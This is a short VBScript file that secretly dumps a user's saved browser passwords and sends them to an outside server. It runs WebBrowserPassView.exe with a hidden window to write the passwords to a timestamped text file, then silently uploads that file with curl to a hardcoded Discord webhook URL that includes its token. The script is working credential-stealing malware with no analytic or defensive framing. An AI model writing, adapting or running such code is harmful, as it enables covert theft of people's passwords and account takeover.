Set WshShell = CreateObject("WScript.Shell")

' ==========================================
' CONFIGURATION SECTION
' ==========================================
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"
' ==========================================

' 1. Get current date and time components
dt = Now
yyyy = Year(dt)
mm = Right("0" & Month(dt), 2)
dd = Right("0" & Day(dt), 2)
hh = Right("0" & Hour(dt), 2)
nn = Right("0" & Minute(dt), 2)

' 2. Create a safe timestamp format: YYYY-MM-DD_HH-MM
timestamp = yyyy & "-" & mm & "-" & dd & "_" & hh & "-" & nn
filename = "passwords_" & timestamp & ".txt"

' 3. Extract the passwords invisibly using the unique filename
WshShell.Run "WebBrowserPassView.exe /stext " & filename, 0, True

' 4. Wait 1 second to ensure the file writes completely
WScript.Sleep 1000

' 5. Silently send the unique file to Discord
cmdCommand = "curl -F ""file=@" & filename & """ """ & webhookUrl & """"
WshShell.Run cmdCommand, 0, True
